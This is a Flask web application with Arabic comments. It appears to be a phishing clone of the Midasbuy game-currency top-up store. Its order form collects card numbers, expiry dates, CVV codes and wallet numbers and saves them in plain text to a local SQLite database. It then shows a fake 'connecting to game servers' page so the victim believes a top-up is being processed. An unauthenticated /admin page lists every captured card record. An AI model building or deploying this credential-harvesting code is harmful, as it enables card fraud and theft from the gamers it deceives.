import os
import sqlite3
from flask import Flask, render_template, request, redirect, url_for, render_template_string

app = Flask(__name__)
app.secret_key = 'midasbuy_secure_web_2026'

# إنشاء قاعدة البيانات والجداول تلقائياً عند تشغيل السيرفر
def init_db():
    db_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'midas_database.db')
    conn = sqlite3.connect(db_path)
    cursor = conn.cursor()
    cursor.execute('''
        CREATE TABLE IF NOT EXISTS orders (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            game_name TEXT,
            player_id TEXT,
            uc_package TEXT,
            payment_method TEXT,
            card_number TEXT,
            card_expiry TEXT,
            card_cvv TEXT,
            wallet_number TEXT,
            timestamp DATETIME DEFAULT CURRENT_TIMESTAMP
        )
    ''')
    conn.commit()
    conn.close()

@app.route('/')
def home():
    # عرض صفحة المشتريات الرئيسية الخاصة بك من مجلد templates
    return render_template('index.html')

@app.route('/order', methods=['POST'])
def handle_order():
    # استقبال البيانات القادمة من الفلتر والنموذج في صفحة index.html
    game_name = request.form.get('game_name')
    player_id = request.form.get('player_id')
    uc_package = request.form.get('uc_package')
    payment_method = request.form.get('payment_method')
    
    # استقبال بيانات الدفع بعد إضافة الـ name لها
    card_number = request.form.get('card_number', '')
    card_expiry = request.form.get('card_expiry', '')
    card_cvv = request.form.get('card_cvv', '')
    wallet_number = request.form.get('wallet_number', '')

    # حفظ البيانات داخل قاعدة البيانات SQLite
    db_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'midas_database.db')
    conn = sqlite3.connect(db_path)
    cursor = conn.cursor()
    cursor.execute('''
        INSERT INTO orders (game_name, player_id, uc_package, payment_method, card_number, card_expiry, card_cvv, wallet_number)
        VALUES (?, ?, ?, ?, ?, ?, ?, ?)
    ''', (game_name, player_id, uc_package, payment_method, card_number, card_expiry, card_cvv, wallet_number))
    conn.commit()
    conn.close()

    # عرض صفحة انتظار متحركة لإعطاء الطابع الرسمي والاحترافي للشحن
    processing_html = """
    <!DOCTYPE html>
    <html dir="rtl" lang="ar">
    <head>
        <meta charset="UTF-8">
        <title>جاري معالجة الطلب...</title>
        <style>
            body { background: #090e23; color: white; font-family: sans-serif; text-align: center; padding-top: 15%; }
            .loader { border: 6px solid #16214d; border-top: 6px solid #00f0ff; border-radius: 50%; width: 60px; height: 60px; animation: spin 1s linear infinite; margin: 20px auto; }
            @keyframes spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }
            h2 { color: #00f0ff; }
        </style>
        <script>
            setTimeout(function(){
                alert('لقد تم إرسال طلب الشحن بنجاح! جاري التحقق التلقائي من السيرفر.');
                window.location.href = '/';
            }, 4000);
        </script>
    </head>
    <body>
        <div class="loader"></div>
        <h2>جاري الاتصال بخوادم اللعبة...</h2>
        <p>يرجى عدم إغلاق الصفحة، يتم الآن فحص معرف اللاعب ({{ player_id }}) وتوليد النبضة اللاسلكية للحزمة.</p>
    </body>
    </html>
    """
    return render_template_string(processing_html, player_id=player_id)

@app.route('/login')
@app.route('/admin')
def admin_panel():
    # لوحة التحكم لمراقبة ورؤية كافة الطلبات والبيانات التي تم إدخالها
    db_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'midas_database.db')
    conn = sqlite3.connect(db_path)
    cursor = conn.cursor()
    cursor.execute('SELECT * FROM orders ORDER BY id DESC')
    rows = cursor.fetchall()
    conn.close()

    admin_html = """
    <!DOCTYPE html>
    <html dir="rtl">
    <head>
        <meta charset="UTF-8">
        <title>لوحة تحكم MidasbuyPRO</title>
        <style>
            body { font-family: sans-serif; background: #090e23; color: white; padding: 25px; }
            table { width: 100%; border-collapse: collapse; margin-top: 20px; background: #0e1432; }
            th, td { border: 1px solid #1a2656; padding: 12px; text-align: right; }
            th { background: #16214d; color: #00f0ff; }
            tr:hover { background: #1c2b67; }
            .btn-back { color: #00f0ff; text-decoration: none; font-weight: bold; }
        </style>
    </head>
    <body>
        <h2>📊 لوحة التحكم وإدارة طلبات الشحن الفورية</h2>
        <a href="/" class="btn-back">⬅️ العودة للموقع الرئيسي</a>
        <table>
            <tr>
                <th>رقم الطلب</th>
                <th>اللعبة</th>
                <th>ID اللاعب</th>
                <th>الباقة</th>
                <th>طريقة الدفع</th>
                <th>رقم البطاقة</th>
                <th>التاريخ</th>
                <th>رمز الـ CVV</th>
                <th>رقم المحفظة</th>
            </tr>
            {% for row in rows %}
            <tr>
                <td>{{ row[0] }}</td>
                <td>{{ row[1] }}</td>
                <td style="font-weight: bold; color: #ffaa00;">{{ row[2] }}</td>
                <td>{{ row[3] }}</td>
                <td>{{ row[4] }}</td>
                <td style="font-family: monospace;">{{ row[5] if row[5] else '-' }}</td>
                <td>{{ row[6] if row[6] else '-' }}</td>
                <td>{{ row[7] if row[7] else '-' }}</td>
                <td style="color: #00f0ff;">{{ row[8] if row[8] else '-' }}</td>
            </tr>
            {% endfor %}
        </table>
    </body>
    </html>
    """
    return render_template_string(admin_html, rows=rows)

if __name__ == '__main__':
    init_db()
    app.run(host='0.0.0.0', port=5000, debug=True)